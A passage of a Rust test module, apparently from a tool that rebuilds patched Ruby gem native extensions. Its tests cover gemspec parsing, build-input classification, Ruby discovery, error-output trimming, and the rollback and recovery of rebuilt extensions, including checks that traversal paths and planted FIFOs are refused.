    remove_dir_if_exists(&backup)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn info(after: &str) -> PatchFileInfo {
        PatchFileInfo {
            before_hash: "b".repeat(64),
            after_hash: after.to_string(),
            mode: None,
        }
    }

    fn files(keys: &[&str]) -> HashMap<String, PatchFileInfo> {
        keys.iter()
            .map(|k| (k.to_string(), info(&"a".repeat(64))))
            .collect()
    }

    /// What the gemspec of a gem RubyGems builds says: the `ruby` platform,
    /// `lib` as its require path, and `scripts` as its extensions.
    fn built_gem(scripts: &[&str]) -> SpecFacts {
        SpecFacts {
            extensions: ExtensionDecl {
                declared: true,
                entries: scripts.iter().map(|s| s.to_string()).collect(),
            },
            require_paths: vec!["lib".to_string()],
            ..SpecFacts::default()
        }
    }

    #[test]
    fn parses_to_ruby_extensions() {
        let spec = "Gem::Specification.new do |s|\n  s.name = \"json\".freeze\n  \
                    s.extensions = [\"ext/json/ext/generator/extconf.rb\".freeze, \
                    \"ext/json/ext/parser/extconf.rb\".freeze]\nend\n";
        let decl = parse_extensions(spec);
        assert!(decl.declared);
        assert_eq!(
            decl.entries,
            vec![
                "ext/json/ext/generator/extconf.rb",
                "ext/json/ext/parser/extconf.rb"
            ]
        );
    }

    #[test]
    fn ignores_comments_comparisons_and_empty_lists() {
        for spec in [
            "# s.extensions = [\"ext/a/extconf.rb\"]\n",
            "raise if s.extensions == [\"e\"]\n",
            "s.extensions_dir = \"x\"\n",
        ] {
            assert!(!parse_extensions(spec).declared, "{spec}");
        }
        // The vendored backend's test, `.push` / `.concat` included.
        let pushed = parse_extensions("s.extensions.push(\"ext/a/extconf.rb\")\n");
        assert!(pushed.declared);
        assert_eq!(pushed.entries, vec!["ext/a/extconf.rb"]);
        let decl = parse_extensions("s.extensions = EXTS\n");
        assert!(decl.declared);
        assert!(decl.entries.is_empty());
    }

    #[test]
    fn native_by_name_follows_the_issue_list() {
        for path in [
            "ext/json/ext/parser/parser.c",
            "ext/a/a.h",
            "src/x.CPP",
            "ext/a/a.hh",
            "ext/a/a.m",
            "lib/parser.y",
            "ext/a/lexer.rl",
            "ext/a/extconf.rb",
            "extconf.rb",
            "ext/a/depend",
        ] {
            assert!(is_native_by_name(path), "{path}");
        }
        for path in ["lib/a.rb", "depend", "README.md", "ext/a/.c", "lib/c"] {
            assert!(!is_native_by_name(path), "{path}");
        }
    }

    #[test]
    fn classify_counts_files_under_declared_script_dirs() {
        let decl = built_gem(&["ext/foo/Cargo.toml"]);
        let scope = classify(
            &decl,
            &files(&["ext/foo/src/lib.rs", "lib/foo.rb", "package/ext/foo/x.c"]),
        );
        assert_eq!(
            scope.inputs,
            vec!["ext/foo/src/lib.rs", "package/ext/foo/x.c"]
        );
        assert!(scope.builds_extensions);
    }

    /// An entry that fixes a file's permissions alone changes no byte the
    /// build reads, so it is no build input, wherever the file is. The
    /// same file with a content change, or with unchanged content and no
    /// mode (the record shape that existed before modes), still is one.
    #[test]
    fn classify_leaves_out_permissions_only_entries() {
        use crate::manifest::schema::FileMode;
        let decl = built_gem(&["ext/foo/extconf.rb"]);
        let entry = |before: &str, after: &str, mode: Option<&str>| PatchFileInfo {
            before_hash: before.repeat(64),
            after_hash: after.repeat(64),
            mode: mode.map(|m| FileMode::parse(m).unwrap()),
        };
        let all: HashMap<String, PatchFileInfo> = HashMap::from([
            ("ext/foo/foo.c".to_string(), entry("a", "a", Some("0644"))),
            (
                "ext/foo/extconf.rb".to_string(),
                entry("a", "a", Some("0755")),
            ),
            ("lib/foo.rb".to_string(), entry("a", "a", Some("0644"))),
        ]);
        let scope = classify(&decl, &all);
        assert!(scope.inputs.is_empty(), "{:?}", scope.inputs);

        let mut changed = all.clone();
        changed.insert("ext/foo/foo.c".to_string(), entry("a", "b", Some("0644")));
        assert_eq!(classify(&decl, &changed).inputs, vec!["ext/foo/foo.c"]);

        let mut legacy = all;
        legacy.insert("ext/foo/foo.c".to_string(), entry("a", "a", None));
        assert_eq!(classify(&decl, &legacy).inputs, vec!["ext/foo/foo.c"]);
    }

    #[test]
    fn classify_without_extensions_keeps_c_but_drops_grammars() {
        let scope = classify(
            &SpecFacts::default(),
            &files(&["lib/parser.y", "lib/parser.rb", "ext/x.c"]),
        );
        assert_eq!(scope.inputs, vec!["ext/x.c"]);
        assert!(!scope.builds_extensions);
        let ruby_only = classify(&SpecFacts::default(), &files(&["lib/parser.y"]));
        assert!(ruby_only.inputs.is_empty());
    }

    /// Non-compiled C / Objective-C files outside `ext/` in a gem that builds
    /// nothing (templates, fixtures) are plain files.
    #[test]
    fn classify_without_extensions_ignores_c_outside_ext() {
        let scope = classify(
            &SpecFacts::default(),
            &files(&["lib/templates/App.m", "test/fixtures/a.c", "lib/a.h"]),
        );
        assert!(scope.inputs.is_empty());
    }

    /// A root-level script makes the files beside it inputs, not `lib/`.
    #[test]
    fn classify_root_level_script_counts_top_level_files_only() {
        let decl = built_gem(&["extconf.rb"]);
        let scope = classify(&decl, &files(&["extconf.rb", "foo.c", "lib/foo.rb"]));
        assert_eq!(scope.inputs, vec!["extconf.rb", "foo.c"]);
    }

    #[test]
    fn confined_ext_dir_only_names_this_gems_dir_under_home() {
        let copy = GemCopy::of(Path::new("/h/gems/a-1")).unwrap();
        assert_eq!(
            confined_ext_dir(&copy, "extensions/p/3.4.0/a-1"),
            Some(PathBuf::from("/h/extensions/p/3.4.0/a-1"))
        );
        for bad in [
            "/home/ci",
            "../../../..",
            "extensions/p/3.4.0/other-1",
            "extensions/../../x/a-1",
            "extensions/p/a-1",
            "gems/p/3.4.0/a-1",
        ] {
            assert_eq!(confined_ext_dir(&copy, bad), None, "{bad}");
        }
    }

    #[test]
    fn unknown_scripts_make_ext_tree_native() {
        let decl = built_gem(&[]);
        let scope = classify(&decl, &files(&["ext/foo/build.rs", "lib/a.rb"]));
        assert_eq!(scope.inputs, vec!["ext/foo/build.rs"]);
    }

    #[test]
    fn gem_copy_needs_a_gems_dir() {
        let copy = GemCopy::of(Path::new("/h/gems/json-2.10.1")).unwrap();
        assert_eq!(copy.home, Path::new("/h"));
        assert_eq!(
            copy.spec_path,
            Path::new("/h/specifications/json-2.10.1.gemspec")
        );
        assert!(GemCopy::of(Path::new("/h/bundler/gems2/json-abc")).is_none());
    }

    /// A relative crawl root reaches Ruby (run from the project dir) and
    /// `extconf.rb` (run from the ext dir) as absolute paths, `..` dropped
    /// the way Ruby's `File.expand_path` drops it.
    #[test]
    fn gem_copy_of_a_relative_path_is_absolute() {
        let copy = GemCopy::of(Path::new("proj/../vendor/ruby/3.4.0/gems/json-2.10.1")).unwrap();
        let expected = std::env::current_dir().unwrap().join("vendor/ruby/3.4.0");
        assert_eq!(copy.home, expected);
        assert!(copy.spec_path.is_absolute());
        assert!(copy.gem_dir.is_absolute());
        assert!(!copy
            .gem_dir
            .components()
            .any(|c| c == std::path::Component::ParentDir));
    }

    #[test]
    fn gem_name_strips_version_and_platform() {
        assert_eq!(gem_name_of("json-2.10.1"), "json");
        assert_eq!(gem_name_of("ruby-prof-1.7.0"), "ruby-prof");
        assert_eq!(gem_name_of("nokogiri-1.16.0-x86_64-linux"), "nokogiri");
        assert_eq!(gem_name_of("weird"), "weird");
    }

    #[test]
    fn stderr_tail_drops_boilerplate_and_caps_lines() {
        let mut text: String = (0..30).map(|i| format!("line {i}\n")).collect();
        text.push_str("\nGem files will remain installed in /x for inspection.\n");
        let tail = stderr_tail(&text);
        assert!(tail.starts_with("line 0\n"));
        assert!(tail.ends_with("line 29"));
        let long: String = (0..45).map(|i| format!("line {i}\n")).collect();
        let tail = stderr_tail(&long);
        assert!(tail.starts_with("line 15\n"));
        assert!(tail.ends_with("line 44"));
        assert_eq!(
            stderr_tail(""),
            "the build exited with an error and no output"
        );
    }

    /// #2117: for a failed `extconf.rb` the last lines of the output are
    /// mkmf's list of configuration options and a pointer to an `mkmf.log`
    /// that is removed with the failed build; the cause comes before both.
    #[test]
    fn stderr_tail_keeps_the_cause_of_a_failed_extconf() {
        let mut text = String::from(
            "ERROR: Failed to build gem native extension.\n\n\
             checking for libpq-fe.h... no\n\
             Can't find the 'libpq-fe.h header\n\
             \x20 sudo apt install libpq-dev\n\
             *** extconf.rb failed ***\n\
             Could not create Makefile due to some reason, probably lack of necessary\n\
             libraries and/or headers.  Check the mkmf.log file for more details.  You may\n\
             need configuration options.\n\n\
             Provided configuration options:\n",
        );
        for i in 0..40 {
            text.push_str(&format!("\t--with-opt-{i}\n"));
        }
        text.push_str(
            "\nTo see why this extension failed to compile, please check the mkmf.log which \
             can be found here:\n\n  /home/.socket-patch-build/pg-1.6.2/home/extensions/x/3.3.0/\
             pg-1.6.2/mkmf.log\n\nextconf failed, exit code 1\n\n\
             Gem files will remain installed in /x for inspection.\n\
             Results logged to /x/gem_make.out\n",
        );
        let tail = stderr_tail(&text);
        assert_eq!(
            tail,
            "ERROR: Failed to build gem native extension.\n\
             checking for libpq-fe.h... no\n\
             Can't find the 'libpq-fe.h header\n\
             \x20 sudo apt install libpq-dev\n\
             *** extconf.rb failed ***\n\
             Could not create Makefile due to some reason, probably lack of necessary\n\
             libraries and/or headers.  Check the mkmf.log file for more details.  You may\n\
             need configuration options.\n\
             extconf failed, exit code 1"
        );
    }

    /// Only mkmf's own block is dropped: tab-indented lines elsewhere (a
    /// Ruby backtrace, `make` output) stay, and so does a line after the
    /// pointer that is not the log's path.
    #[test]
    fn stderr_tail_keeps_indented_lines_outside_the_option_list() {
        let text = "extconf.rb:5:in `rename': No such file (Errno::ENOENT)\n\
                    \tfrom extconf.rb:5:in `<main>'\n\
                    Provided configuration options:\n\
                    \t--with-opt-dir\n\
                    make: *** [Makefile:245: pg.o] Error 1\n\
                    \tcompilation terminated.\n\
                    To see why this extension failed to compile, please check the mkmf.log \
                    which can be found here:\n\
                    make failed, exit code 2\n";
        assert_eq!(
            stderr_tail(text),
            "extconf.rb:5:in `rename': No such file (Errno::ENOENT)\n\
             \tfrom extconf.rb:5:in `<main>'\n\
             make: *** [Makefile:245: pg.o] Error 1\n\
             \tcompilation terminated.\n\
             make failed, exit code 2"
        );
    }

    #[test]
    fn probe_output_parses() {
        assert_eq!(
            parse_extensions_dir(
                "warning: a shim talking\nother\tline\nsp_extensions_dir\t/h/extensions/p/3.4.0\n"
            ),
            Some(PathBuf::from("/h/extensions/p/3.4.0"))
        );
        for unreadable in ["", "sp_gem_dir\t/x\n", "sp_extensions_dir\t\n"] {
            assert_eq!(parse_extensions_dir(unreadable), None, "{unreadable:?}");
        }
    }

    fn first_require_path(spec_text: &str) -> Option<String> {
        parse_require_paths(spec_text).and_then(|paths| paths.into_iter().next())
    }

    /// The require path is read from the `to_ruby` text RubyGems installs,
    /// stub comment and all, and defaults to RubyGems' `lib`.
    #[test]
    fn require_path_is_read_from_the_gemspec_text() {
        let to_ruby = "# -*- encoding: utf-8 -*-\n# stub: a 1 ruby other\n\n\
                       Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
                       s.require_paths = [\"ext/lib\".freeze, \"lib\".freeze]\nend\n";
        assert_eq!(first_require_path(to_ruby).as_deref(), Some("ext/lib"));
        for (spec, expected) in [
            ("s.require_paths = ['lib']\n", Some("lib")),
            ("s.name = \"a\"\n", Some("lib")),
            ("# s.require_paths = [\"x\"]\n", Some("lib")),
            ("raise if s.require_paths == [\"x\"]\n", Some("lib")),
            ("s.require_paths_extra = [\"x\"]\n", Some("lib")),
            ("s.require_paths = PATHS\n", None),
        ] {
            assert_eq!(first_require_path(spec).as_deref(), expected, "{spec}");
        }
    }

    /// A gem copy with an installed extension dir and a to_ruby gemspec.
    fn installed_gem(home: &Path, require_path: &str) -> GemCopy {
        let gem_dir = home.join("gems/a-1");
        std::fs::create_dir_all(gem_dir.join("lib")).unwrap();
        std::fs::create_dir_all(home.join("extensions/p/3.4.0/a-1")).unwrap();
        std::fs::create_dir_all(home.join("specifications")).unwrap();
        std::fs::write(
            home.join("specifications/a-1.gemspec"),
            format!(
                "Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
                 s.require_paths = [\"{require_path}\".freeze]\n  \
                 s.extensions = [\"ext/a/extconf.rb\".freeze]\nend\n"
            ),
        )
        .unwrap();
        GemCopy::of(&gem_dir).unwrap()
    }

    /// A stand-in `ruby` that answers the extensions-dir question with
    /// `<home>/extensions/<platform>/3.4.0` and records its arguments.
    #[cfg(unix)]
    fn fake_ruby(dir: &Path, platform: &str) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        let ruby = dir.join("ruby");
        std::fs::write(
            &ruby,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$3 $4\" >> '{}'\n\
                 printf 'sp_extensions_dir\\t%s\\n' \"$4/extensions/{platform}/3.4.0\"\n",
                dir.join("calls").display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&ruby, std::fs::Permissions::from_mode(0o755)).unwrap();
        ruby
    }

    /// [`find_ruby`] over a script written a moment ago: a sibling test
    /// forking in between holds its write fd until it execs, and the spawn
    /// fails with ETXTBSY (os error 26) for that long.
    #[cfg(unix)]
    async fn find_fresh_ruby(
        copy: &GemCopy,
        env: &RubyEnv,
        preflight: &Preflight,
    ) -> Result<Probe, String> {
        loop {
            match find_ruby(copy, env, preflight.clone(), None).await {
                Err(why) if why.contains("os error 26") => {
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
                found => return found,
            }
        }
    }

    /// The Ruby is matched to the install by where it builds extensions for
    /// the gem home, a question that names no file of the gem, and the lib
    /// dir comes from the gemspec's text.
    #[cfg(unix)]
    #[tokio::test]
    async fn find_ruby_asks_only_for_the_extensions_dir() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let copy = installed_gem(&home, "lib");
        let bin = tmp.path().join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        let ruby = fake_ruby(&bin, "p");
        let env = RubyEnv {
            cwd: tmp.path().to_path_buf(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        let mut preflight = Preflight {
            installed: installed_extension_dirs(&copy),
            candidates: vec![ruby.clone()],
            require_paths: vec!["lib".to_string()],
        };
        assert_eq!(preflight.installed, [home.join("extensions/p/3.4.0/a-1")]);

        let probe = find_fresh_ruby(&copy, &env, &preflight).await.unwrap();
        assert_eq!(probe.ruby, ruby);
        assert_eq!(probe.extension_dir, home.join("extensions/p/3.4.0/a-1"));
        assert_eq!(probe.lib_dir, copy.gem_dir.join("lib"));
        assert_eq!(lib_rel(&probe, "a/a.so").as_deref(), Some("lib/a/a.so"));
        assert_eq!(
            std::fs::read_to_string(bin.join("calls")).unwrap(),
            format!("extensions_dir {}\n", home.display()),
            "the probe names the gem home, not the gemspec"
        );

        // A Ruby of another platform builds elsewhere: not the owner.
        let other = tmp.path().join("other");
        std::fs::create_dir_all(&other).unwrap();
        preflight.candidates = vec![fake_ruby(&other, "q")];
        let why = find_fresh_ruby(&copy, &env, &preflight).await.unwrap_err();
        assert!(why.contains("another Ruby's"), "{why}");
        assert!(why.contains(OWNED_BY_ANOTHER_RUBY), "{why}");
    }

    /// A gem with no extension dir, or whose require path leaves the gem
    /// dir (lib copies are only ever written inside the gem), is refused
    /// from its files, before a Ruby is looked for.
    #[tokio::test]
    async fn preflight_refuses_from_files_alone() {
        let tmp = tempfile::tempdir().unwrap();
        let env = RubyEnv {
            cwd: tmp.path().to_path_buf(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        for require_path in ["../../elsewhere", "/abs"] {
            let home = tmp.path().join(require_path.replace(['/', '.'], "_"));
            let copy = installed_gem(&home, require_path);
            let why = rebuild_preflight(&copy, &env, false).await.unwrap_err();
            assert!(why.contains("require path"), "{require_path}: {why}");
        }
        let home = tmp.path().join("unbuilt");
        let copy = installed_gem(&home, "lib");
        std::fs::remove_dir_all(home.join("extensions")).unwrap();
        let why = rebuild_preflight(&copy, &env, false).await.unwrap_err();
        assert!(why.contains("no compiled extension dir"), "{why}");
    }

    /// A rebuild interrupted before RubyGems created the new extension dir
    /// leaves the install-time build parked beside where it was. That gem
    /// is not one "installed by a RubyGems older than 2.2": its build is
    /// there to put back.
    #[tokio::test]
    async fn a_parked_build_is_not_a_missing_one() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let copy = installed_gem(&home, "lib");
        let ext = home.join("extensions/p/3.4.0/a-1");
        std::fs::rename(&ext, ext.with_file_name(".a-1.socket-patch-old")).unwrap();
        let env = RubyEnv {
            cwd: tmp.path().to_path_buf(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        // Without a `ruby` on PATH the preflight still refuses, for that.
        match rebuild_preflight(&copy, &env, false).await {
            Ok(preflight) => assert_eq!(preflight.installed, [ext]),
            Err(why) => assert!(why.contains("no `ruby` was found"), "{why}"),
        }
    }

    /// A gem whose rebuild was cut short: the install-time build parked
    /// beside the extension dir, and whatever `left` says the build got to
    /// in the extension dir and the `lib/` copy.
    fn interrupted_gem(home: &Path, left: Option<(&str, bool)>) -> (GemCopy, PathBuf, PathBuf) {
        let copy = installed_gem(home, "lib");
        let ext = home.join("extensions/p/3.4.0/a-1");
        let parked = ext.with_file_name(".a-1.socket-patch-old");
        std::fs::create_dir_all(ext.join("a")).unwrap();
        std::fs::write(ext.join("a/a.so"), b"original").unwrap();
        std::fs::write(ext.join(BUILD_COMPLETE), b"").unwrap();
        std::fs::create_dir_all(copy.gem_dir.join("lib/a")).unwrap();
        std::fs::write(copy.gem_dir.join("lib/a/a.so"), b"original").unwrap();
        std::fs::rename(&ext, &parked).unwrap();
        if let Some((bytes, complete)) = left {
            std::fs::create_dir_all(ext.join("a")).unwrap();
            std::fs::write(ext.join("a/a.so"), bytes).unwrap();
            std::fs::write(copy.gem_dir.join("lib/a/a.so"), bytes).unwrap();
            if complete {
                std::fs::write(ext.join(BUILD_COMPLETE), b"").unwrap();
            }
        }
        (copy, ext, parked)
    }

    /// The parked build goes back where it was, with the `lib/` copy the
    /// interrupted build replaced, whether that build had created the
    /// extension dir yet or not. A second call finds nothing to do.
    #[test]
    fn an_interrupted_rebuild_is_put_back() {
        for left in [None, Some(("half-built", false))] {
            let tmp = tempfile::tempdir().unwrap();
            let (copy, ext, parked) = interrupted_gem(tmp.path(), left);
            assert!(
                recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap(),
                "{left:?}"
            );
            assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"original");
            assert!(ext.join(BUILD_COMPLETE).is_file(), "{left:?}");
            assert_eq!(
                std::fs::read(copy.gem_dir.join("lib/a/a.so")).unwrap(),
                b"original",
                "{left:?}"
            );
            assert!(!parked.exists(), "{left:?}");
            assert!(!recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap());
        }
    }

    /// A build that finished (the run died before recording it, or `gem
    /// pristine` ran since) is not traded for the older parked one.
    #[test]
    fn a_finished_build_stands_over_a_parked_one() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, ext, parked) = interrupted_gem(tmp.path(), Some(("rebuilt", true)));
        assert!(recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap());
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"rebuilt");
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/a.so")).unwrap(),
            b"rebuilt"
        );
        assert!(!parked.exists());
    }

    /// A parked build another process still holds belongs to a rebuild
    /// that is running, not to an interrupted one: it is left alone.
    #[cfg(unix)]
    #[test]
    fn a_rebuild_still_running_elsewhere_is_left_alone() {
        let tmp = tempfile::tempdir().unwrap();
        let (copy, ext, parked) = interrupted_gem(tmp.path(), Some(("half-built", false)));
        let held = lock_build_dir(&parked).unwrap();
        assert!(held.is_some(), "a directory can be locked here");
        let refused = recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap_err();
        assert_eq!(refused.kind(), std::io::ErrorKind::WouldBlock);
        assert!(recovery_refusal(&copy, &refused).contains("right now"));
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"half-built");
        assert_eq!(std::fs::read(parked.join("a/a.so")).unwrap(), b"original");

        // The holder gone (its process ended), the build is put back. A
        // sibling test forking right now keeps a copy of the descriptor,
        // and the lock with it, until it execs.
        drop(held);
        let recovered = loop {
            match recover_interrupted_rebuild_sync(&copy, Some("lib")) {
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                recovered => break recovered.unwrap(),
            }
        };
        assert!(recovered);
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"original");
    }

    /// Parking a build keeps what a run that dies mid-build needs: the
    /// build itself (locked while the rebuild lives) and its marker. A
    /// failed build puts the copy back as it was.
    #[test]
    fn a_parked_build_keeps_its_marker_and_goes_back_whole() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = installed_gem(tmp.path(), "lib");
        let ext = tmp.path().join("extensions/p/3.4.0/a-1");
        std::fs::create_dir_all(ext.join("a")).unwrap();
        std::fs::write(ext.join("a/a.so"), b"previous").unwrap();
        std::fs::create_dir_all(copy.gem_dir.join("lib/a")).unwrap();
        std::fs::write(copy.gem_dir.join("lib/a/a.so"), b"previous").unwrap();
        std::fs::write(copy.gem_dir.join(MARKER_FILE), b"{}").unwrap();
        let probe = Probe {
            ruby: PathBuf::from("/r"),
            gem_dir: copy.gem_dir.clone(),
            extension_dir: ext.clone(),
            require_path: "lib".to_string(),
            require_paths: vec!["lib".to_string()],
            lib_dir: copy.gem_dir.join("lib"),
            facts: None,
        };

        let aside = set_aside(&copy, &probe).unwrap();
        let parked = parked_build_path(&ext);
        assert_eq!(aside.old_ext.as_deref(), Some(parked.as_path()));
        assert!(!ext.exists() && parked.join("a/a.so").is_file());
        assert_eq!(
            std::fs::read(copy.gem_dir.join(MARKER_FILE)).unwrap(),
            b"{}"
        );
        #[cfg(unix)]
        assert_eq!(
            lock_build_dir(&parked).unwrap_err().kind(),
            std::io::ErrorKind::WouldBlock,
            "the rebuild holds its parked build"
        );

        // What a failed build leaves, then the way back.
        std::fs::create_dir_all(ext.join("a")).unwrap();
        std::fs::write(ext.join("a/a.so"), b"broken").unwrap();
        std::fs::write(copy.gem_dir.join("lib/a/a.so"), b"broken").unwrap();
        put_back(&copy, &probe, aside).unwrap();
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"previous");
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/a.so")).unwrap(),
            b"previous"
        );
        assert_eq!(
            std::fs::read(copy.gem_dir.join(MARKER_FILE)).unwrap(),
            b"{}"
        );
        assert!(!parked.exists());
    }

    #[test]
    fn ruby_candidates_include_the_prefix_ruby() {
        let tmp = tempfile::tempdir().unwrap();
        let prefix = tmp.path();
        let home = prefix.join("lib/ruby/gems/3.4.0");
        std::fs::create_dir_all(home.join("gems/a-1")).unwrap();
        std::fs::create_dir_all(prefix.join("bin")).unwrap();
        let exe = if cfg!(windows) { "ruby.exe" } else { "ruby" };
        std::fs::write(prefix.join("bin").join(exe), "").unwrap();
        let copy = GemCopy::of(&home.join("gems/a-1")).unwrap();
        let elsewhere = tempfile::tempdir().unwrap();
        assert_eq!(
            ruby_candidates(&copy, elsewhere.path())[0],
            prefix.join("bin").join(exe)
        );
        // A prefix inside the scanned project is never run.
        assert!(!ruby_candidates(&copy, prefix).contains(&prefix.join("bin").join(exe)));
    }

    /// Lay down a gem whose socket-patch build replaced the backed-up
    /// install-time build (`with_marker`: the marker was written).
    fn rebuilt_gem(home: &Path, with_marker: bool) -> PathBuf {
        let gem_dir = home.join("gems/a-1");
        let ext = home.join("extensions/p/3.4.0/a-1");
        std::fs::create_dir_all(ext.join("a")).unwrap();
        std::fs::create_dir_all(gem_dir.join("lib/a")).unwrap();
        std::fs::write(ext.join("a/a.so"), b"patched").unwrap();
        std::fs::write(ext.join("a/extra.so"), b"patched").unwrap();
        std::fs::write(gem_dir.join("lib/a/a.so"), b"patched").unwrap();
        std::fs::write(gem_dir.join("lib/a/extra.so"), b"patched").unwrap();
        let backup = gem_dir.join(BACKUP_DIR);
        std::fs::create_dir_all(backup.join("ext/a")).unwrap();
        std::fs::create_dir_all(backup.join("lib/lib/a")).unwrap();
        std::fs::write(backup.join("ext/a/a.so"), b"original").unwrap();
        std::fs::write(backup.join("ext/gem.build_complete"), b"").unwrap();
        std::fs::write(backup.join("lib/lib/a/a.so"), b"original").unwrap();
        let info = BackupInfo {
            extension_dir: "extensions/p/3.4.0/a-1".into(),
            had_extension_dir: true,
            lib_files: vec!["lib/a/a.so".into()],
            ..BackupInfo::default()
        };
        std::fs::write(backup.join(BACKUP_INFO), serde_json::to_vec(&info).unwrap()).unwrap();
        if with_marker {
            let marker = BuildMarker {
                schema: MARKER_SCHEMA,
                extension_dir: "extensions/p/3.4.0/a-1".into(),
                lib_artifacts: [
                    ("lib/a/a.so".to_string(), String::new()),
                    ("lib/a/extra.so".to_string(), String::new()),
                ]
                .into(),
                ..BuildMarker::default()
            };
            std::fs::write(
                gem_dir.join(MARKER_FILE),
                serde_json::to_vec(&marker).unwrap(),
            )
            .unwrap();
        }
        gem_dir
    }

    /// A planted backup naming a dir outside this gem's extension dir is
    /// refused before anything is deleted.
    #[tokio::test]
    async fn rollback_refuses_a_backup_naming_another_dir() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let victim = tmp.path().join("victim");
        std::fs::create_dir_all(&victim).unwrap();
        std::fs::write(victim.join("keep"), b"x").unwrap();
        let gem_dir = rebuilt_gem(&home, true);
        for label in [victim.display().to_string(), "../../victim".to_string()] {
            let info = BackupInfo {
                extension_dir: label,
                had_extension_dir: true,
                lib_files: Vec::new(),
                ..BackupInfo::default()
            };
            std::fs::write(
                gem_dir.join(BACKUP_DIR).join(BACKUP_INFO),
                serde_json::to_vec(&info).unwrap(),
            )
            .unwrap();
            let env = RubyEnv {
                cwd: home.clone(),
                rebuild: true,
                offline: true,
                progress: None,
            };
            assert!(restore_original_build(&gem_dir, &env).await.is_err());
            assert!(
                victim.join("keep").is_file(),
                "nothing outside the gem home goes"
            );
            assert!(home.join("extensions/p/3.4.0/a-1/a/a.so").is_file());
        }
    }

    /// A FIFO planted where the backup's description goes fails the
    /// rollback fast instead of blocking in open(2).
    #[cfg(unix)]
    #[tokio::test]
    async fn rollback_does_not_block_on_a_planted_fifo() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().to_path_buf();
        let gem_dir = rebuilt_gem(&home, true);
        let info = gem_dir.join(BACKUP_DIR).join(BACKUP_INFO);
        std::fs::remove_file(&info).unwrap();
        let c_path = std::ffi::CString::new(info.as_os_str().as_encoded_bytes()).unwrap();
        // SAFETY: mkfifo on a NUL-terminated path this test owns.
        assert_eq!(unsafe { libc::mkfifo(c_path.as_ptr(), 0o644) }, 0);
        let env = RubyEnv {
            cwd: home.clone(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        let restored = tokio::time::timeout(
            std::time::Duration::from_secs(10),
            restore_original_build(&gem_dir, &env),
        )
        .await
        .expect("rollback blocked on a FIFO");
        assert!(restored.is_err());
        assert_eq!(
            std::fs::read(home.join("extensions/p/3.4.0/a-1/a/a.so")).unwrap(),
            b"patched",
            "nothing was changed"
        );
    }

    #[tokio::test]
    async fn rollback_restores_the_backed_up_build() {
        for with_marker in [true, false] {
            let tmp = tempfile::tempdir().unwrap();
            let home = tmp.path();
            let gem_dir = rebuilt_gem(home, with_marker);
            let env = RubyEnv {
                cwd: home.to_path_buf(),
                rebuild: true,
                offline: true,
                progress: None,
            };
            assert_eq!(restore_original_build(&gem_dir, &env).await, Ok(true));
            let ext = home.join("extensions/p/3.4.0/a-1");
            assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"original");
            assert!(ext.join("gem.build_complete").is_file());
            assert!(
                !ext.join("a/extra.so").exists(),
                "socket-patch's build is gone"
            );
            assert_eq!(
                std::fs::read(gem_dir.join("lib/a/a.so")).unwrap(),
                b"original"
            );
            // Only the marker names socket-patch's extra lib copy.
            assert_eq!(gem_dir.join("lib/a/extra.so").exists(), !with_marker);
            assert!(!gem_dir.join(MARKER_FILE).exists());
            assert!(!gem_dir.join(BACKUP_DIR).exists());
            // Nothing left to restore.
            assert_eq!(restore_original_build(&gem_dir, &env).await, Ok(false));
        }
    }

    /// A marker holds only for the record's own patched sources and the
    /// artifacts' recorded bytes.
    #[test]
    fn marker_holds_checks_sources_and_artifacts() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path();
        let gem_dir = home.join("gems/a-1");
        let ext = home.join("extensions/p/3.4.0/a-1/a");
        std::fs::create_dir_all(&ext).unwrap();
        std::fs::create_dir_all(gem_dir.join("lib/a")).unwrap();
        std::fs::write(ext.join("a.so"), b"built").unwrap();
        std::fs::write(gem_dir.join("lib/a/a.so"), b"built").unwrap();
        let copy = GemCopy::of(&gem_dir).unwrap();
        let hash = compute_git_sha256_from_bytes(b"built");
        let after = "c".repeat(64);
        let record: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), info(&after))].into();
        let scope = NativeScope {
            inputs: vec!["ext/a/a.c".into()],
            builds_extensions: true,
            ..NativeScope::default()
        };
        let marker = BuildMarker {
            schema: MARKER_SCHEMA,
            sources: [("ext/a/a.c".to_string(), after.clone())].into(),
            extension_dir: "extensions/p/3.4.0/a-1".into(),
            ext_artifacts: [("a/a.so".to_string(), hash.clone())].into(),
            lib_artifacts: [("lib/a/a.so".to_string(), hash.clone())].into(),
            grafted: false,
        };
        assert!(marker_holds(&marker, &copy, &scope, &record));

        let other: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), info(&"d".repeat(64)))].into();
        assert!(!marker_holds(&marker, &copy, &scope, &other));

